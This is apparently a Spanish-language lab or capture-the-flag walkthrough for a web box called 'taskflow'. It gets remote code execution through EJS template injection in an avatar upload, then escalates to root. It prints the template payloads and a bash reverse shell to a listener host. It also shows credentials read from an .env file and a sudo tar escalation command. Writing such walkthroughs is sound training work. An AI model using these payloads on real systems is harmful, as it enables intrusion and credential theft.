Arranca la máquina

```
sudo bash autodeploy.sh up
```

Cuando termines

```
sudo bash autodeploy.sh down
```

```
http://127.0.0.1:8080
```

![](<images/Pasted image 20261204131953.png>)

Me registro

![](<images/Pasted image 20261204132034.png>)

En el perfil hay dos piezas que, juntas, huelen a problema: un uploader de avatar y una
"Share card (beta)" que, según la propia nota, "renderiza dinámicamente a partir de tu
avatar". Es decir: subo un fichero y el servidor lo renderiza. Si ese render es EJS y el
contenido lo controlo yo, tengo ejecución de plantillas.

![](<images/Pasted image 20261204132144.png>)

Elijo una imagen PNG de verdad en el perfil, activo Intercept en Burp y pulso Upload. Burp
captura el POST /profile/avatar con el multipart y los bytes reales del PNG

![](<images/Pasted image 20261204132304.png>)

Selecciono los bytes del PNG y los sustituyo por la sonda SSTI de toda la vida, dejando
intactos el nombre y el Content-Type. 

```
<%= 7*7 %>
````

![](<images/Pasted image 20261204132415.png>)

Pido mi "share card" y el servidor devuelve 49

```
http://taskflow.htb/u/gorka/card
```

![](<images/Pasted image 20261204132535.png>)

Repito la subida (igual que antes, con Burp) pero esta vez el cuerpo es un gadget que ejecuta comandos del sistema. En Node/EJS

```
<%- process.mainModule.require('child_process').execSync(query.cmd) %>
```

![](<images/Pasted image 20261204132704.png>)

Ahora cada petición a la tarjeta con ?cmd= ejecuta un comando. Pruebo con id :

http://taskflow.htb/u/gorka/card?cmd=id

![](<images/Pasted image 20261204132824.png>)

```
nc -lnvp 4444
```

```
bash -c 'bash -i >& /dev/tcp/192.168.64.1/4444 0>&1'
```

disparo (URL-encoded)

```
cat /opt/taskflow/.env
```

![](<images/Pasted image 20261204133046.png>)

```
SMTP_USER=mkeller@taskflow.local SMTP_PASS=Harbor2024!Keller
```

```
su mkeller
```

```
cat /home/mkeller/user.txt
```

Como mkeller , reviso qué puedo hacer con sudo. Hay un helper de backups mal configurado:

```
sudo -l
```

![](<images/Pasted image 20261204133253.png>)

```
https://gtfobins.github.io/gtfobins/tar/
```

![](<images/Pasted image 20261204133340.png>)

```
sudo /usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-
action=exec=/bin/bash
```

```
cat /root/root.txt
```

